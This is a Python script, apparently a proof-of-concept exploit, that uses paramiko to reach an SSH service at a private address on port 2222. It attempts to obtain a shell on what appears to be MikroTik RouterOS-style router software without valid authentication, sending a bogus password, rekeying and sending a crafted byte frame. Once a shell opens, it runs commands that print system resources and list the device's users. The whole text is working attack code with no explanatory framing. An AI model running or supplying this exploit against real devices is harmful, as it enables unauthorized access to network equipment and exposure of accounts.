import socket,time,re,paramiko,sys
HOST,PORT="10.5.0.1",2222
identity=b"0"; mask=b"4294967295"; veof=b"\x04"
s=socket.create_connection((HOST,PORT),timeout=10)
t=paramiko.Transport(s); t.banner_timeout=10; t.auth_timeout=10; t.channel_timeout=10
t.completion_event=None; t.start_client(timeout=10)
try: t.auth_password("-2","x")
except Exception as e: print("[1] -2:",type(e).__name__)
t.renegotiate_keys(); print("[2] rekey OK")
try: t.is_authenticated=lambda:True
except: pass
chan=t.open_session(timeout=10)
chan.get_pty(term="vt100",width=120,height=40)
chan.invoke_shell(); print("[3] shell invoked, no auth")
time.sleep(0.6)
chan.send(identity+b"\x00"+mask+b"\x00"+veof+veof)
print("[4] frame sent")
buf=b""; prompt=False; end=time.time()+12
while time.time()<end:
    if chan.recv_ready():
        buf+=chan.recv(65536)
        if b"\x1b[6n" in buf:
            chan.send(b"\x1b[24;80R"); buf=buf.replace(b"\x1b[6n",b"",1)
            print("[5] answered cursor query")
        if b"] >" in buf:
            prompt=True; break
    time.sleep(0.02)
print("[6] prompt found:",prompt)
print("[6b] tail:",repr(buf[-200:]))
if not prompt:
    print("NO PROMPT"); t.close(); sys.exit(2)
def run(cmd,settle=0.8):
    chan.send(cmd.encode()+b"\r")
    b=b""; end=time.time()+8
    while time.time()<end:
        if chan.recv_ready():
            b+=chan.recv(65536)
            if b"] >" in b: break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready(): b+=chan.recv(65536)
    x=b.decode(errors="replace")
    x=re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ","",x)
    return x
for cmd in ["/system resource print","/user print"]:
    print("\n===== CMD:",cmd,"=====")
    print(run(cmd)[:1800])
t.close()
